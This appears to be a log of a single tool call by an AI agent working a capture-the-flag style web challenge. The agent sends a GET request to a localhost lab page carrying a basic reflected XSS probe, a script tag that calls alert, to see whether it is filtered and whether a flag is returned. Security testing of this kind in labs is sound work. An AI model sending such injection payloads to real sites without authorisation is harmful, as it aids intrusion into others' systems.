# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"在反射点注入 \u003cscript\u003ealert('XSS')\u003c/script\u003e，观察是否被过滤及是否返回 flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"XSS","method":"GET","query":{"name":"\u003cscript\u003ealert('XSS')\u003c/script\u003e"},"save-packet":true,"timeout":10,"url":"http://127.0.0.1:32982/page"},"identifier":"test_script_payload"}
```

